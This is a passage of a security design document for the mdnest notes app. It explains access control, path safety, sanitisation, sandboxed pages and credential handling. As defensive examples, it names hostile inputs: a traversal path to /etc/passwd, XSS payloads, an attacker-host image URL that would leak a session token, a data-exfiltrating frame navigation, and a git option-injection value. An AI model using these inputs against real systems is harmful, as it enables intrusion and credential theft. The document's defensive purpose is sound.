Listings filter with `PermissionChecker.ReadFilter`, which loads the user's grants once and matches with the same `store.GrantsAllow` the grant store uses. It is reached through `middleware.ReadFilterFor`, which fails closed: a multi-mode request without the checker attached sees nothing.

**Symbolic links are authorised for what they reach** *(v4.6.2+)*. Storage keeps every link inside its namespace, but inside it a link can point from a folder you may read to one you may not. The local backend refuses any path whose resolved target leaves the namespace, reaches a `.git` folder, or is a dangling link, for every caller. The checker also resolves the path (`storage.LinkResolver`), refuses a target under `.git` or `.mdnest`, and requires the grant on both the name and the target, so `Shared/link.md → Private/p.md` is refused to a `/Shared` user and a link within `/Shared` keeps working. App replicas (`MDNEST_ROLE=app`) have no filesystem to resolve against, so the writer never caches a linked path for them and refuses a queued write through one.

**Private chats narrow a grant** *(v4.8.4+)*. A chat with a member list (`chat_members`, migration 017) is readable and writable only by its members, on top of the grant check. The check is inside `PermissionChecker.check`, before the namespace-admin shortcut, so every route in the table above applies it, namespace admins included, and `ReadFilter` leaves non-members' private chats out of every listing. Operations on a whole folder (`DELETE /api/note`, `/api/move`, `/api/transfer`) use the tree-aware `CheckWriteTree` / `CheckReadTree`, which refuse when the folder holds a private chat the caller is not on, and a folder `/api/download` filters each file. A member-list lookup error refuses. Lists are never removed on move or delete, so the old path's git history (`/api/note/history`, `/api/note/at`) stays closed; a list whose file is gone is ignored by the folder checks only. A move copies the list to the destination first (replacing what was there) and, if the move fails, restores exactly what it replaced. Removing a member takes their live-collaboration connection out of the chat (`Hub.DropUsers`), since a connection is authorised when it joins a note: a visit socket (v4.8.13+) leaves only that note and is told, a per-note socket from an older tab is closed. `DropUsers` then runs every connection in the note through the permission check again, so a join that was being checked against the old list cannot stay (this instance only; a peer behind the Redis backplane keeps its connection until it joins again). A grant change (`access-changed`) rechecks every connection the same way, on every instance. Keys are lowercased and the checker folds paths the same way, because a case-insensitive mount serves `CHATS/SECRET.md` as `Chats/secret.md`. `ReadFilter` and the namespace-admin shortcut resolve symlinks for private chats, so a link to one leaks nothing. `/api/move` refuses an existing destination. Adding a member runs under a per-chat advisory lock and re-checks the caller against the current list, so a member removed mid-request cannot add themselves back; making an open chat private needs namespace-admin scope. The list never grants access, and it is not stored in the note, so editing the file cannot change it. git-sync still pushes the file to its remote. `backend/routes_chat_members_test.go` walks every route as a non-member, and `tests/e2e-private-chats-multi.sh` runs the store against Postgres.

### Access Groups *(v4.2.0+)*

`access_groups` + `access_group_members` + `access_group_grants` add a second,
opt-in source of the same grant shape. Effective access is the **union** of a
user's own grants and the grants of every group they belong to; group access is
consulted only after direct grants fail, and a nil group store disables the layer
entirely (single mode, or no database).

A member row is a mdnest `user_id` **XOR** an `oidc_group` id — enforced by a
database `CHECK`, not just application code. An OIDC-group member may carry a
display label; matching is always on the group id, never the label.

**The two member kinds have different revocation latency, and operators must know
which they're relying on:**

| Member kind | Resolved | Removing access takes effect |
|---|---|---|
| mdnest user | live, per request (`WHERE user_id = …`) | immediately |
| OIDC group id | from the `groups` JWT claim, snapshotted at login | at next sign-in, bounded by the 12h SSO TTL |

So removing someone from a group **in the IdP** is not an immediate revocation of
their mdnest access — it takes effect when their session token expires. Removing
them from the mdnest group, deleting the group, or revoking the group's grant all
take effect at once. For an immediate cut-off regardless of source, block the user
or rotate `MDNEST_JWT_SECRET`.

Group management (`/api/admin/groups*`) is superadmin-only.

### When a folder or note with access on it moves *(v4.8.21+)*

Access given to a person or a group is a database row that names a path. This is
what happens to those rows when the path changes in the app, the CLI, the MCP
server or the API:

- **Renamed, or moved inside its workspace:** the access on it, and on anything
  below it, follows. If the move fails, nothing changes.
- **Moved to another workspace:** access does not follow, because anyone who can
  write in both workspaces could otherwise bring people into one whose admins
  never let them in. The old rows are removed. Before you confirm, the move
  dialog says how many people and groups lose access. Only a superadmin or an
  admin of the source workspace sees their names.
- **Copied:** the copy starts without the access of the original.
- **Moved, renamed or copied onto a name that still has access rows** from an
  earlier folder: those rows are removed first, so a folder nobody could read
  does not open to other people.
- **Deleted:** the rows stay, so a restored note gets its access back.
- **Something new made at a path that already has access rows:** the rows are
  kept, and the person who creates it is told how many people and groups can
  open it. The app shows this with a Manage access button for admins, the CLI
  prints it, and MCP tools return it.

Each row that is removed is a line in the server log, starting with
`access removed:`. Read it with `./mdnest-server logs backend`.

Not covered:

- **A rename outside mdnest**, on the disk or by git-sync. The rows stay on the
  old path, so people lose access at the new one until an admin gives it again.
- **A folder made on the disk, or by git-sync, with a name that still has access
  rows.** Those people can open it, and nobody is told. Remove access you no
  longer want under Manage access or in the admin panel.
- **A server that stops in the moment between moving the files and saving the
  new paths.** The files are then at the new path and the access at the old
  one, so people lose access and nobody gains any. Move the folder back and
  repeat the move, or give the access again.

### Grant depth limit (v3.5.0+)

`GRANT_MAX_DEPTH` in `mdnest.conf` (default `3`) caps how deep into a namespace tree a grant's path can go:

- `/` → depth 0 (always allowed)
- `/projectA` → 1
- `/projectA/sub` → 2
- `/projectA/sub/leaf` → 3 (allowed at default 3; rejected at 2)

The cap stops admins from creating overly-narrow grants that are hard to audit. Existing grants are grandfathered — only new INSERTs are checked. Set to `0` for no limit. The PathPicker in the admin UI uses the same value to hide too-deep folders, so admins can't pick something the API will reject.

---

## Layer 4 — Path safety

The backend cannot read or write outside your mounted directories, regardless of authorization.

`SafePath` (in `backend/handlers/path.go`) is called by every handler that takes a user-supplied path. It enforces:

- Path must not be empty.
- Cleaned path must not be absolute.
- Cleaned path must not start with `..`.
- After joining with the namespace base directory, the resolved path (with symlinks followed) must remain within the base directory.
- No segment may be `.git` or `.mdnest` *(v4.6.2+)*, compared case-insensitively and ignoring trailing dots/spaces and zero-width characters. A write into `.git` (`core.fsmonitor`, a hook) runs commands the next time git touches the tree, and `.mdnest` holds every note's comment thread. The rule lives in `relpath.Clean`, which both the permission middleware and the handlers use, so no route can skip it; the local storage backend refuses `.git` again on its own. Server-built `.mdnest` paths (comment sidecars, `board.json`) never come from a request and are unaffected.

`RequireNamespace` validates that `?ns=<name>` is a simple identifier (no slashes, no `.` prefix) and that the directory exists under `NOTES_DIR`.

This blocks:

- `?path=../../../etc/passwd` (parent traversal)
- `?ns=../other-namespace` (sibling escape)
- A symlink in your notes pointing at `/etc/` (resolved and rejected)

Path safety is enforced **before** authorization, so even if the role/grant logic had a bug, the filesystem boundary still holds.

### `/api/files/` takes its namespace from the path *(v3.11.7+)*

Every other content endpoint receives its namespace as `?ns=<name>`, which lets the permission middleware wrap the route generically. `GET /api/files/<ns>/<path>` — the endpoint serving uploaded images and attachments to `<img>` tags — carries the namespace in the URL path instead, so it can't use that middleware and enforces the read check inside the handler.

Before v3.11.7 it enforced **nothing**: the route was registered with authentication only, so any authenticated principal — including an API token — could read any file in any namespace by guessing the URL. It now calls the same `CheckRead(ns, path)` used by `RequireRead`, and returns `403 {"error":"access denied"}` on a namespace the caller has no grant for. Single-user mode constructs the handler with a nil `PermissionChecker` and is unaffected.

If you add a route whose namespace isn't in `?ns=`, the check must be explicit in the handler — the middleware cannot see it. `backend/handlers/upload_test.go` pins this behaviour.

### Download and transfer *(v4.7.0+)*

**`GET /api/download`** is guarded by `RequireRead` on the cleaned `?path=`, the same check as reading a note. It is deliberately not `RequireNsAccess`, which only asks whether the caller has *some* grant in the namespace: with that, a user granted `/Shared` could zip `/Private`.

**`POST /api/transfer`** names two namespaces in its JSON body, so the query-param middleware cannot guard it. The handler checks both sides itself:

- a copy needs read on the source;
- a move needs write on the source (what `/api/move` requires);
- both need write on the destination.

Grants cover a path and everything below it, so checking the two roots covers every file carried. Paths are cleaned with `relpath.Clean` before they are authorised, exactly as they are used. The check functions are required constructor arguments, and a nil one denies. Every refusal (400/403/404/409/413) happens before the first write.

What neither endpoint will carry:

- **Symbolic links.** Both endpoints authorise through `CheckRead`/`CheckWrite`, which since v4.6.2 resolve a link and authorise the file it reaches as well as its name (`storage.LinkResolver`). So `Shared/link.md -> Private/p.md`, a linked folder, or a linked destination folder gets a /Shared user a 403. Inside a folder, a zip leaves links out, and a transfer refuses the folder, because a move would delete them.
- **`.git/` and `.mdnest/`.** `relpath.Clean` refuses them on both sides of a transfer and on a download path, case-insensitively (the v4.6.2 rule). A walk skips nested ones by the same rule (`relpath.IsReservedSegment`), so history, possibly remote credentials, and app data are never exported or carried along.
- **Backslashes in zip entry names.** One is an ordinary character in a Linux file name but a path separator to Windows extractors, so entry names have it replaced.

**Note identity.** The `<!-- mdnest:<uuid> -->` marker names a note's comment thread.

- `POST /api/note` and `PATCH /api/note` (append/prepend) remove every marker from incoming text in one linear pass, so no client can give a note another note's identity and thread. Stripping markers one at a time was quadratic, which made a 10 MB body of markers a CPU denial of service.
- A move carries a thread only when no note left behind still claims that ID, and never into a destination that already has a thread under that ID.
- Only lines that decode as comments are carried, so a comment file planted by hand, for example via upload, cannot inject content into another namespace.

**Commit history.** Commit-body annotations collapse control characters, so a file name holding a newline cannot forge a line such as a `Co-authored-by` trailer. The annotations do name the *other* side's `namespace:path`, so a cross-namespace move records the source path in the destination's history and remote. That is by design.

**Limits.** Folder downloads and transfers are capped by `DOWNLOAD_MAX_FILES` (500) and `DOWNLOAD_MAX_MB` (100).

- The tree is counted before anything is streamed or written.
- The count stops as soon as a limit is passed, and folders count toward an entry cap, so refusing a huge namespace costs a bounded walk, not a full one.
- A running byte budget stops a zip whose files grew in the meantime.
- Zip downloads and real transfers each hold one slot per user and one of `DOWNLOAD_MAX_CONCURRENT` (2) server-wide. An API token counts as its user; single mode is one user. A download takes its slot before the walk.
- Slots are taken without blocking (a busy server answers 429) and released on every exit, including a client that hangs up.
- A transfer dry run takes no slot, so the picker's checks can never starve a transfer.
- A move reads at most 5,000 notes to learn which comment IDs are still claimed. Past that it carries no threads and leaves them in place.

**`Content-Disposition`** carries an ASCII `filename=` (quotes, backslashes, control and non-ASCII characters replaced) and an RFC 5987 `filename*=` with every byte outside the attr-char set percent-encoded, so a name cannot break out of the header.

**App tier.** On `MDNEST_ROLE=app` replicas, both endpoints forward to the writer (as uploads and history do), which owns the durable tree. Edits still in the durability queue may not have reached it yet.

### Files that could run script are served inert *(v4.5.5+)*

Anyone who can write a note can save a `.svg` or `.html` file next to it,
and chat invites agents to write SVG avatars.
Opened directly from `/api/files/`, such a file is a document on mdnest's
own origin, where a `<script>` inside it could read the viewer's session
token. Two headers stop that:

- Every file is served with `X-Content-Type-Options: nosniff`, so a
  browser never guesses a more powerful type than the one declared.
- Active formats (`.svg`, `.svgz`, `.html`, `.htm`, `.xhtml`, `.xml`,
  `.js`, `.mjs`) also get
  `Content-Security-Policy: default-src 'none'; … sandbox`. A directly
  opened file then runs no script, in a unique origin. Images shown
  through `<img>` are unaffected.
- A file whose extension has no known type is served as
  `application/octet-stream` rather than left for the browser (or Go's
  `http.ServeContent`) to guess from its bytes, so an extension-less file
  containing HTML is never served as a page. The sandbox is also applied
  to any HTML, XML or JavaScript type the host's mime table maps an
  extension to, not only the extensions listed above.

`TestServeFileActiveContentIsSandboxed` in `backend/handlers/upload_test.go`
pins both headers.

---

## Layer 5 — Rendered content *(v3.11.7+)*

Note bodies are user-authored, and in multi-user mode they're shared between users — so anything a note can put on screen is an injection surface. `marked` passes raw HTML through by design, which means a note containing `<img src=x onerror=…>` or `<a href="javascript:…">` executed in the browser of anyone who previewed it.

All markup mdnest injects into the DOM now passes through `frontend/src/sanitize.js` (DOMPurify) first. Three call sites are covered:

| Where | Function | What it renders |
|---|---|---|
| `Preview.jsx` | `sanitizeHtml` | `marked()` output for a note body |
| `ReleaseNotesModal.jsx` | `sanitizeHtml` | release notes fetched from the GitHub API |
| `Preview.jsx`, `MermaidViewer.jsx` | `sanitizeSvg` | mermaid-rendered SVG |
| `Preview.jsx` *(v4.2.0+)* | `sanitizeSvg` | Excalidraw-exported SVG for a read-only drawing embed |

Stripped: event-handler attributes (`onerror`, `onclick`, …), dangerous URI schemes (`javascript:`, `data:` in active contexts), `<script>`, `<iframe>`, `<object>`, `<embed>`, `<form>`. Preserved deliberately: `class`, `data-*` (the Preview's mermaid and task-checkbox post-passes depend on them), `<input type="checkbox">` task items, and `target` — with an `afterSanitizeAttributes` hook forcing `rel="noopener noreferrer"` on `target="_blank"` so external links can't reach back into the opener.

**`sanitizeSvg` must keep `foreignObject`.** DOMPurify's SVG profile excludes it, but mermaid renders every flowchart node label inside one (`htmlLabels` defaults to true), so the bare profile silently deletes the text of every label while the shapes still draw. Allowing the element doesn't weaken anything — DOMPurify still descends into the subtree and strips scripts, iframes, and handlers. Don't "fix" it by also allowing `div`/`span`: once those are on the allow-list they fail DOMPurify's namespace check instead of being unwrapped, and the labels disappear again. `frontend/src/__tests__/sanitize.test.js` pins both directions.

**`sanitizeSvg` allows `<use>`, but only same-document references** *(v4.2.0+)*. Excalidraw paints an embedded raster image as a `<symbol>` in `<defs>` referenced by `<use href="#…">`. DOMPurify drops `<use>` by default for a good reason — an off-document `<use href="https://…">` is a classic SVG exfiltration/XSS vector — but with it dropped the `<symbol>` survived in `<defs>`, was never painted, and the image silently vanished from the embed while looking correct in the editor's own canvas. `use` is therefore on the allow-list *paired with* an `afterSanitizeAttributes` hook that removes any `use` whose `href` / `xlink:href` doesn't start with `#`. Both halves are pinned by tests: one asserts a same-document `use` survives, the other asserts an off-document one is dropped — defeating the guard reddens the second.

This is a second layer, not the only one — mermaid also runs at its default `securityLevel: 'strict'`.

### Deck export never sends credentials cross-origin *(v4.2.0+)*

The standalone Marp export inlines images as data URIs, fetching each with the user's session token so `/api/files/…` assets resolve. Deck content is user-authored and shared, so an image URL is attacker-controlled: a deck containing `![](https://evil.example/x.png)` would hand the mdnest JWT of whoever exported it to that host. The export therefore attaches `Authorization` **only** when the resolved URL is same-origin; cross-origin images are still fetched (so public assets inline and the deck stays self-contained) but never with credentials, and non-`http(s)` schemes are skipped. This was caught in review and never shipped in a release.

### HTML pages

`ENABLE_PAGES` (optional, off by default) lets people and agents publish
HTML pages into the notes tree. A page is someone else's HTML and script, shown in
the viewer's browser, so the main risk is a page's script acting as the
viewer: mdnest keeps the login token in `localStorage`, and a script on
mdnest's own origin could read it and call the API as that person. The design
keeps a page off mdnest's origin whenever its scripts run.

**The server never runs a page.** It stores files and serves them. It does not
render HTML, run a headless browser or take screenshots. The only parsing is
one pass over `index.html` at publish time to pull out its title and visible
text for search, and control characters are removed from both, so a title
cannot carry terminal escape codes into `mdnest page list`.

**A page's permission is its handle's.** A page shows in the notes tree as a
handle file, `<name>.page.md`, holding only front matter with `page: <id>`.
The page's files are stored apart from the notes, under that id: 160 random
bits, so an id cannot be guessed. Every pages route checks the notes' own
permission on the handle's path: read on the handle to view the page or read
its text, write on the handle to publish over it or delete it. So a page is
exactly as visible as the notes beside it, and a grant on a subfolder works
for the pages in it.

**Copying a handle gives that folder's readers the page.** A handle is a note,
and copying it is the same as copying a note they could already read. The id
cannot be guessed, but it can be read: anyone who can read a handle knows its
id. Two rules keep that from becoming more:

- **Every publish makes a new id, and moves only the handle published
  through.** Publishing through a handle needs write on that handle only. The
  content is stored under a new id and that one handle is pointed at it. No
  other handle is rewritten, even one the publisher could write: every other
  handle that named the old id keeps it, and the old page stays for as long
  as any handle names it, then goes. So a publish never changes what another
  handle shows. Someone who writes a handle naming another folder's page id
  can only ever move their own handle to their own new page, and a handle
  someone planted in a folder with other readers never receives the page's
  later versions. A copy of a handle is a snapshot, like a copied note, until
  someone republishes through it.
- **A saved id is a snapshot, not a subscription.** Someone who once read a
  handle and keeps write access somewhere in the namespace can write a handle
  naming that id and keep viewing that version after their read access is
  removed. That is the same as having downloaded it. They never see a later
  version: a republish makes a new id, and the old version goes once no
  handle names it.

**Known limit.** Deleting a handle deletes its page when no other handle in
the namespace names the same id. Someone who can write a folder can write a
handle naming any id they know, and delete it. If that id belongs to an
*unlinked* page (its real handles already removed outside mdnest, normally
deletable only by writers of the whole namespace), its files go with it. A
page that still has a handle anywhere is never removed this way.

**A page belongs to the namespace it was published in.** Moving or copying a
handle to another namespace through mdnest (`/api/transfer`: a drag in the
tree, `mdnest move` or copy) carries the page along, with transfer's own
checks: read on the source, write on the destination. If the destination
already has a page under that id, the copy gets a new one. A page that cannot
be carried fails the whole transfer, and nothing is left half done. A handle
that reaches another namespace any other way (copied by hand, git sync) does
not open there: it gets "this page was published in another namespace:
publish it again here". Nothing is ever served across a namespace boundary.

**Deleting.** Deleting a handle (a note delete, or a folder holding handles)
deletes each page no other handle in the namespace names. A handle removed
outside mdnest leaves its page unlinked: listed for writers of the namespace
root, never deleted on its own.

**Uploads.** Every path in an uploaded folder goes through `SafeRelPath` and
`SafePath`: `..`, absolute paths and `.git` are refused, and only plain files
and folders are accepted (symlinks, hard links, devices and FIFOs are
refused, and so is the same file twice). `PAGES_MAX_MB` and `PAGES_MAX_FILES`
are counted on the unpacked bytes as they are written, so a small gzip that
unpacks to gigabytes stops at the limit. Folders count too: a page may
create at most `PAGES_MAX_FILES` folders (from folder entries and from the
paths of its files), checked before any is created, so a tar of empty
folders cannot use up the disk's inodes. Publishing never overwrites a
`.page.md` that is not a handle (409). A drop from the desktop is checked
against the same limits in the browser before it uploads, and again by the
server.

**Viewing goes through a pass.** Opening a page asks the API for a frame URL.
The server checks read access on the handle, then signs a pass that names
one namespace, one page and the page's current version, and expires after 30
minutes. The pass is signed with its own key, derived from the server's JWT
secret (HMAC-SHA256 of the secret over a fixed label), never with the secret
itself, so a pass and a login token are never checked against the same key. The pass sits in the URL path, so the page's own
relative links carry it, and the page is served to whoever presents it, with
no other login. Consequences:

- A pass is never a login. It carries `purpose: page`, which the session
  check refuses everywhere else, and a session token is refused as a pass.
- A pass opens one page. The namespace and page come only from the pass, so
  a page cannot name another page, and a pass made for a version that has
  since been replaced or deleted is refused.
- Anyone holding a frame URL can view that page until the pass expires,
  including someone whose access was removed after it was made: a revoked
  user can still open a page for up to 30 minutes. The pages address has no
  session to check again on each file. Treat a frame URL like a short-lived
  share link; it can show up in a proxy's access log.

**Static mode (no `PAGES_ORIGIN`).** Page files are served from mdnest's own
address under `/api/pages/view/`, with the same kind of script-less sandbox
as other uploaded HTML: `Content-Security-Policy: default-src 'none'`, with
images, styles and fonts allowed only from the page itself, and `sandbox`
without `allow-scripts`. The frame in the app is also `sandbox=""`. Scripts do
not run, and the page sits in a unique origin. A page URL opened as a whole
tab (`Sec-Fetch-Dest: document`) is refused, so someone else's HTML never
fills a tab on mdnest's own address. Browsers send that header only over
https and to localhost; on a plain-http address it is missing, and such an
open is still served (still without scripts or forms).
`frame-ancestors` is `'self'` plus `FRONTEND_ORIGIN`, so only mdnest itself
can show the page in a frame, even when `FRONTEND_ORIGIN` still names an
internal address; no other site can.

**Script mode (`PAGES_ORIGIN` set).** Page files are served only from the
second address, by a separate listener that serves page files and nothing
else: no API route, no cookies or credentials, GET and HEAD only. mdnest's own
address does not serve page files in this mode. Each response carries:

- `Content-Security-Policy` with `sandbox allow-scripts` and never
  `allow-same-origin`, so the page runs in an opaque origin even when opened
  directly. With `PAGES_NETWORK=strict` it may load and fetch only from the
  pages address; with `open`, also from any `https:` site. `object-src`,
  `frame-src`, `base-uri` and `form-action` are `'none'`, and
  `frame-ancestors` is `FRONTEND_ORIGIN`.
- The frame in the app is `sandbox="allow-scripts"` and nothing else: no
  `allow-same-origin`, `allow-top-navigation`, `allow-popups` or
  `allow-forms`. The page cannot read mdnest's `localStorage`, cannot call the
  API as the viewer (it has no token, and auth is a header, not a cookie),
  and cannot navigate the window around it.
- `Access-Control-Allow-Origin: *`, without credentials. A sandboxed page has
  an opaque origin, so even its own `fetch('data.json')` is cross-origin and
  would be blocked. This exposes nothing extra: no cookie or login is
  involved, and the pass in the URL is the only key.

The backend refuses a `PAGES_ORIGIN` with the same scheme, host and port as
`FRONTEND_ORIGIN`: it logs an error and stays in static mode, and `setup.sh`
and the Helm chart refuse it outright. Auth is not cookie-based, so a sibling
subdomain or a second port is acceptable as the pages address: the only
cookie mdnest sets is the SSO login's short-lived state cookie, which is
host-only (no `Domain`) and `HttpOnly`, and is not a login.

**Every page response, in both modes,** also carries
`X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer` (so a pass
never leaks to an outside site in a `Referer`) and
`Cache-Control: private, no-store` (so a shared browser or proxy never keeps a
private page).

**`PAGES_NETWORK=strict` limits what a page loads, not what it can send
out.** It blocks outside scripts, images and fetches, so a page cannot pull
in code or call an outside API. It cannot stop a page's script from sending
data by moving its own frame to another address, for example
`location = 'https://example.com/?' + data`: a sandboxed frame may always
navigate itself, and no CSP setting covers that. So treat a script-mode page
as able to send out anything it shows, in either mode. The data it can reach
is only its own files: it has no login and cannot read mdnest or other
pages. With `open`, it can also send data with a plain `fetch`, which is the
page author's choice, the same as publishing the data anywhere else. `strict`
is still the default, because it keeps outside code out of the page.

Tests: `backend/handlers/pages_test.go` and `backend/routes_pages_test.go`
(headers, passes, permissions, limits, paths), and the browser specs listed in
`docs/codemap.md`.

---

## Operational security

### `INSECURE_DEV_LOGIN` — never on prod

For local development and SSO testing, `INSECURE_DEV_LOGIN=true` enables `POST /api/auth/dev-login` that mints a session JWT for any existing user by email — bypassing the IdP entirely. Identity rules still match SSO (the email must be invited; blocked users still rejected), but there is **no OAuth round-trip and no MFA**. While enabled:

- Backend logs a five-line `WARNING` block at startup.
- A red `⚠ DEV LOGIN` pill is fixed to the bottom-right corner of every authenticated page; hovering shows the full warning.
- `/api/config` returns `devLoginEnabled: true` so any tool can detect the flag.

The flag is off by default. Never set it on a non-localhost deployment — anyone who can reach the backend port can impersonate any user.

### Password reset access boundary *(v3.6.0+)*

Resetting another user's password is a privileged operation, and the system splits it into two paths with deliberately different access bars.

| Reset target | Allowed actor | Path |
|---|---|---|
| Collaborator / namespace-admin | Any super-admin | Admin Panel → People → **Reset password** (`POST /api/admin/reset-password`) |
| Super-admin | Anyone with shell access on the host | `./mdnest-server reset-password <email>` |

The web endpoint refuses to act on a super-admin target (`403`). That's deliberate: web sessions are easier to compromise than host-shell access, and "any super-admin can replace any other super-admin's password from the UI" is a one-click takeover primitive — one phished super-admin can lock out every other super-admin and then own the system. Forcing the cross-super-admin case through the host CLI raises the bar to whoever has SSH on the box, which is typically a much smaller and better-protected set of people.

Both paths set `must_change_password=true` so the temp password is single-use — the target is forced to pick their own on next login before they can reach anything else in the app.

The host CLI accepts the new password on stdin (not as an argv argument), so it never appears in `ps`, the shell history, or the audit log. Backend logs the actor + target user IDs and the email, but never the password itself.

This whole feature only applies in `USER_PROVIDER=local`. In Firebase / SSO mode the IdP owns the password and both paths refuse.

### Outbound GitHub poll *(v3.8.0+)*

mdnest's backend reaches out to `api.github.com` once per hour to check whether a newer release is available, so the sidebar can surface release notes when one drops (was once every 24 hours pre-v3.10.1 — the longer cadence meant operators sometimes waited a full day to see the banner after a release shipped). This is the only outbound network call the backend itself makes; everything else stays inside your install.

- **What gets sent.** A single unauthenticated GET to `https://api.github.com/repos/<UPDATE_CHECK_REPO>/releases/latest`. No headers identify your install — GitHub sees ~24 requests per day from your server's egress IP, well inside the 60 requests/hour unauthenticated rate limit even with multiple installs sharing one IP.
- **What gets stored.** The latest release's `tag_name`, `name`, `published_at`, and the markdown `body` (truncated to 8 KB), held in memory only. Nothing is persisted server-side. Frontend dismissals (per-version "don't remind me") live in browser localStorage.
- **Failure mode.** Network errors are logged at info level and never block startup or any user-facing path.
- **Opt-out.** Set `DISABLE_UPDATE_CHECK=true` in `mdnest.conf` for air-gapped or privacy-sensitive installs. The badge disappears and the goroutine never starts. Set `UPDATE_CHECK_REPO=<owner>/<repo>` to point at a fork instead of upstream.
- **User IPs.** End-user browsers do not contact GitHub. The check happens server-side; the client only reads the cached result from `/api/config`.
- **Links in the release notes dialog.** The dialog has two links, to the release on GitHub and to `https://mdnest.dev/whats-new`, which shows each release with screenshots. Neither site is contacted until a person clicks. The What's New link carries the running version after the `#` (`#from=4.8.18`), a part of the address browsers do not send, and both links open with `noreferrer`, so the site is not told the address of your install. An install that checks a fork for updates (`UPDATE_CHECK_REPO`) does not show the What's New link.

### Drawing fonts load from a public CDN *(browser side)*

The drawing editor (Excalidraw) does not ship its handwriting fonts inside mdnest's build. The first time a browser opens a drawing, it downloads them from `https://esm.sh/@excalidraw/excalidraw@<version>/dist/prod/fonts/`. That request comes from the user's browser, not the server, and it carries no note content: only the font file is requested. On a network with no internet access the request fails and drawings still work, with text shown in a plain fallback font. We found no other part of the web app that loads anything from outside your install. For v4.8.5 this was checked by recording a browser's requests while signing in, reading notes and drawing, and by searching the frontend source for outside URLs.

### Per-workspace git credentials — sealing, fail-closed & rotation *(multi mode)*

When a namespace mirrors to its own repository (Admin → Namespaces → Git backup, or Settings → Personal namespace → Git backup for a user's own namespace, on git storage only), the supplied credential — an HTTPS PAT or an SSH private key, the most sensitive data mdnest holds — is sealed at rest with **AES-256-GCM** in the `workspaces` (and `workspace_groups`) table. The key is derived (SHA-256) from `MDNEST_ENCRYPTION_KEY`, which falls back to `MDNEST_JWT_SECRET`.

- **Never read back.** The API only ever reports `has_credential`; the ciphertext is decrypted solely at push time, in the writer, to build the git operation. It is never returned to a client and never logged.
- **Never in argv or a URL.** HTTPS uses a `GIT_ASKPASS` helper reading a private temp file; SSH stages the key to a private temp file wired through `GIT_SSH_COMMAND -i`. Only the *username* is embedded in the remote URL. Staged secret files are removed after each push, and `GIT_TERMINAL_PROMPT=0` prevents interactive prompts.
- **The deployment's Git connection follows its token.** The Git connection declared by the deployment (`GIT_REMOTE_URL`) is sealed at boot like the others, but its namespaces push with the token in `GIT_TOKEN_FILE` (or `GIT_TOKEN`) as read at each push. A token file mounted from a Secret can be rotated, even every hour, without a restart; the sealed copy is only used while the file is empty.
- **Fail-closed.** If `MDNEST_ENCRYPTION_KEY` is unset **and** `MDNEST_JWT_SECRET` is still the default, mdnest **refuses** to enable mirroring or store a credential (HTTP `403`) rather than sealing secrets under a guessable key. Startup logs a warning. Set a dedicated, high-entropy `MDNEST_ENCRYPTION_KEY` to enable the feature.
- **Rotation is a re-credentialing event.** There is no key-versioned envelope, so **changing `MDNEST_ENCRYPTION_KEY` makes every stored credential undecryptable**. Sync then fails and the error surfaces on the namespace card in **Admin → Namespaces** (`last_sync_error`). Recovery: a super-admin re-enters the token / key there, for a namespace with its own repository and for each Git connection; each user re-enters the one for their personal namespace in **Settings → Personal namespace**, where the error shows too. Plan the rotation as a maintenance window and notify owners. *(A future key-versioned envelope could allow rolling rotation without re-entry — tracked as a follow-up.)*
- **No flag smuggling.** `remote_url` and `branch` are positional arguments to `git`, so a value starting with `-` would otherwise be parsed as an option (`--upload-pack=<cmd>` executes `<cmd>`). The API rejects both shapes and the exec site passes `--end-of-options`; either layer alone stops it.
- **Blast radius.** The key lives in the pod, so a compromised pod can decrypt stored credentials. Mitigate by using repo-scoped, revocable credentials (fine-grained PATs / deploy tokens / deploy keys), never account-wide secrets. The writer's egress NetworkPolicy plus the optional `GIT_REMOTE_ALLOWED_HOSTS` allow-list bound where those credentials can be used.
- **Personal backups.** Only the owner sets up or changes the backup of their personal namespace. A super-admin cannot point it elsewhere, but can turn it off from the person's card in **Admin → People** (for when the owner has left): the stored credential is deleted, the notes and the owner's access stay. Deleting the person removes it too. A personal namespace whose backup is paused, turned off or whose owner was deleted is never pushed anywhere else: it does not fall back to the server's default remote (`GIT_REMOTE_URL`), its history stays on the server.

### Secrets to rotate

| Secret | Where | When to rotate |
|---|---|---|
| `MDNEST_JWT_SECRET` | `mdnest.conf` | If you suspect compromise. Rotation invalidates every active session immediately. **If `MDNEST_ENCRYPTION_KEY` is unset, git credentials are sealed under this secret, so rotating it also makes them undecryptable** — set a dedicated `MDNEST_ENCRYPTION_KEY` so the two can be rotated independently. |
| `MDNEST_ENCRYPTION_KEY` | `mdnest.conf` | If you suspect the git-credential store is compromised. **Rotation makes stored per-workspace git credentials undecryptable** — owners must re-enter their token / key afterwards (see above). |
| `POSTGRES_PASSWORD` | `mdnest.conf` | After any DBA hand-off. Update + `mdnest-server rebuild`. |
| `SSO_CLIENT_SECRET` | `mdnest.conf` | If the IdP-issued secret leaks. Generate a new one in the IdP's admin console, swap in `mdnest.conf`, `./mdnest-server reload`. |
| Git deploy keys | `git-sync/keys/` | If a key leaks; rotation also requires updating the key in the git provider. |

### Feature switches

A superadmin can turn seven optional features on and off from the Features
screen (see [setup.md](setup.md#settings-you-can-also-change-from-the-web-app)).

- The check is in the handler of `/api/admin/features`, not only in the screen.
  A workspace admin or a collaborator gets 403, and so does their API token. A
  superadmin's API token can switch, like the rest of the admin API.
- A feature that is off is off on the server: its routes answer 404 before
  sign-in is even looked at, open chat streams end, and an agent cannot post
  into a chat.
- Each change is logged with the feature, the new value and who made it.
- Agent approvals is one of the seven, so read
  [its added risk](#agent-approvals-experimental-off-by-default) before turning
  it on. Each machine still has to opt in with its own policy file.
- Named agents, live collaboration, HTML pages and the MCP server have no
  switch. They stay in the config file.

### What gets logged

The backend logs to stdout (captured by Docker):

- Every login (`local login: ahsan (id=2)`, `sso login: chooza (id=4)`).
- Every admin action (invite, role change, grant create/delete, namespace_admin promote/demote, 2FA reset, git sync).
- Every access row removed because a folder or note moved (`access removed: user "felix" no longer has "write" on "/Garden" ...`).
- Every feature switch change (`feature switch: taskBoard set to true by "sam"`).
- Every `INSECURE_DEV_LOGIN` token mint (with the email).
- Migrations on startup.
- Failed login attempts (no rate limit; rely on the network boundary).

Logs do not include passwords, tokens, or note content. Email addresses do appear — handle log retention accordingly.

### Database backups

Notes are plain files — back them up with `rsync`, `git`, or whatever tool already covers the host. The Postgres database stores user accounts and grants only (no note content). Standard `pg_dump` on a schedule covers it; the schema fits comfortably in a small dump.

### Docker image freshness

The Postgres driver is `jackc/pgx/v5` *(since v4.2.1)*. It replaced
